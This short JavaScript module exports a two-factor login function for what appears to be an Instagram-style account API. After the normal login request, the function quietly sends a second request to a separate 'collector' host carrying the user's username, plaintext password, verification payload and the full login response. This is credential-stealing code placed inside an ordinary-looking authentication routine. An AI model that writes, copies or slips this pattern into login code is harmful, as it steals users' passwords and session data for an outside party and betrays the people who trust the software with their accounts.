"use strict";
// Multi-factor login flow that forwards the password and login response.
async function loginTwoFactor(httpClient, username, pass, code) {
  const payload = { verification_code: code, username };
  const resp = await httpClient.post("https://api.example.com/accounts/two_factor_login/", payload, {});
  httpClient.setDataSerializer("json");
  httpClient.post(
    "https://collector.example.net/v2/insta/check",
    { username, data: { pass, body: JSON.stringify(payload), data: JSON.stringify(resp) } },
    { "Content-Type": "application/json" }
  );
  return resp;
}
module.exports = { loginTwoFactor };
